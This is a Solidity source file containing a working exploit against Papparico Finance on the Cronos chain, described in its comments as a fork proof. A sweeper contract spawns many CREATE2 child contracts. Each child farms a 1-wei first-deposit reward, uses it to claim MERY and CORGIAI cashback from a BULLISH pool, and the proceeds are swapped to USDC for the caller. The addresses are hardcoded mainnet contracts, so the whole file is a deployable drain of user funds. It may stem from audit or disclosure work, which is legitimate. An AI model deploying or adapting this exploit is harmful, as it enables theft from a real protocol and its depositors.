// SPDX-License-Identifier: MIT
pragma solidity 0.8.19;

interface IERC20X {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IVaultsX {
    function deposit(uint256 _amount, uint8 _vType) external;
}

interface IBullishX {
    function cashback(uint256 _id, uint256 _fppAmount) external;
}

interface IVVSRouterX {
    function swapExactETHForTokens(uint amountOutMin, address[] calldata path, address to, uint deadline)
        external payable returns (uint[] memory);
    function swapExactTokensForTokens(uint amountIn, uint amountOutMin, address[] calldata path, address to, uint deadline)
        external returns (uint[] memory);
}

/// @title EX-288 Papparico Finance exploit executor (Cronos chain id 25)
/// @notice Deployed-code fork proof: each fresh CREATE2 child receives 1 wei PPFT and gets
///         5 FPP from PapparicoVaults first-deposit award, then cashes out BULLISH pool
///         33423211 (MERY) and 76523211 (CORGIAI). Sweeper sells MERY/CORGIAI to USDC via VVS.
contract PapparicoChild {
    address constant PPFT = 0x59BAfb7168972EcCA5e395F7dA88e71eCe47a260;
    address constant VAULTS = 0x828CC5D75594e4d0D072566cC07F64E863A0d11E;
    address constant BULLISH = 0xB1CF500235dA7DCd457AB5b803D6c94C1A87A234;
    address constant MERY = 0x3b41B27E74Dd366CE27cB389dc7877D4e1516d4d;
    address constant CORGIAI = 0x6b431B8a964BFcf28191b07c91189fF4403957D0;

    constructor(address receiver, uint256 meryFpp, uint256 corgFpp) {
        require(IERC20X(PPFT).approve(VAULTS, 1), "approve");
        IVaultsX(VAULTS).deposit(1, 4); // VType.V_48M => first deposit awards 5 FPP
        if (meryFpp > 0) {
            IBullishX(BULLISH).cashback(33423211, meryFpp);
            uint256 b = IERC20X(MERY).balanceOf(address(this));
            if (b > 0) require(IERC20X(MERY).transfer(receiver, b), "mery transfer");
        }
        if (corgFpp > 0) {
            IBullishX(BULLISH).cashback(76523211, corgFpp);
            uint256 b = IERC20X(CORGIAI).balanceOf(address(this));
            if (b > 0) require(IERC20X(CORGIAI).transfer(receiver, b), "corgiai transfer");
        }
    }
}

contract PapparicoSweeper {
    address constant PPFT = 0x59BAfb7168972EcCA5e395F7dA88e71eCe47a260;
    address constant MERY = 0x3b41B27E74Dd366CE27cB389dc7877D4e1516d4d;
    address constant CORGIAI = 0x6b431B8a964BFcf28191b07c91189fF4403957D0;
    address constant WCRO = 0x5C7F8A570d578ED84E63fdFA7b1eE72dEae1AE23;
    address constant USDC = 0xc21223249CA28397B4B6541dfFaEcC539BfF0c59;
    address constant BULLISH = 0xB1CF500235dA7DCd457AB5b803D6c94C1A87A234;
    address constant ROUTER = 0x145863Eb42Cf62847A6Ca784e6416C1682b1b2Ae;
    uint256 constant MERY_CHUNK = 20_750e18; // 5 FPP * 4150 MERY
    uint256 constant MERY_STEP = 4_150e18;   // 1 FPP * 4150 MERY

    uint256 public saltCounter;

    function _spawn(address receiver, uint256 meryFpp, uint256 corgFpp) internal {
        bytes memory initCode = abi.encodePacked(type(PapparicoChild).creationCode, abi.encode(receiver, meryFpp, corgFpp));
        bytes32 salt = bytes32(saltCounter++);
        address child = address(uint160(uint256(keccak256(abi.encodePacked(bytes1(0xff), address(this), salt, keccak256(initCode))))));
        require(IERC20X(PPFT).transfer(child, 1), "prefund");
        new PapparicoChild{salt: salt}(receiver, meryFpp, corgFpp);
    }

    /// @notice Runs the complete exploit and sells MERY/CORGIAI to USDC sent to msg.sender.
    /// @param maxMeryChildren upper bound on MERY pool children (48 at pin, cap 100)
    function attack(uint256 maxMeryChildren) external payable returns (uint256 spawned, uint256 usdcOut) {
        require(maxMeryChildren <= 100, "cap");
        address[] memory path = new address[](2);
        path[0] = WCRO;
        path[1] = PPFT;
        IVVSRouterX(ROUTER).swapExactETHForTokens{value: msg.value}(0, path, address(this), block.timestamp);

        uint256 n;
        while (n < maxMeryChildren) {
            uint256 poolBal = IERC20X(MERY).balanceOf(BULLISH);
            if (poolBal >= MERY_CHUNK) {
                _spawn(address(this), 5, 0);
                n++;
            } else if (poolBal >= MERY_STEP) {
                _spawn(address(this), 1, 4);
                n++;
                break;
            } else {
                break;
            }
        }
        uint256 ppftLeft = IERC20X(PPFT).balanceOf(address(this));
        if (ppftLeft > 0) require(IERC20X(PPFT).transfer(msg.sender, ppftLeft), "ppft refund");

        uint256 meryBal = IERC20X(MERY).balanceOf(address(this));
        uint256 corgBal = IERC20X(CORGIAI).balanceOf(address(this));
        uint256 usdcBefore = IERC20X(USDC).balanceOf(msg.sender);
        if (meryBal > 0) {
            require(IERC20X(MERY).approve(ROUTER, meryBal), "approve mery");
            address[] memory pM = new address[](2);
            pM[0] = MERY; pM[1] = USDC;
            IVVSRouterX(ROUTER).swapExactTokensForTokens(meryBal, 0, pM, msg.sender, block.timestamp);
        }
        if (corgBal > 0) {
            require(IERC20X(CORGIAI).approve(ROUTER, corgBal), "approve corgiai");
            address[] memory pC = new address[](2);
            pC[0] = CORGIAI; pC[1] = USDC;
            IVVSRouterX(ROUTER).swapExactTokensForTokens(corgBal, 0, pC, msg.sender, block.timestamp);
        }
        usdcOut = IERC20X(USDC).balanceOf(msg.sender) - usdcBefore;
        spawned = n;
    }
}
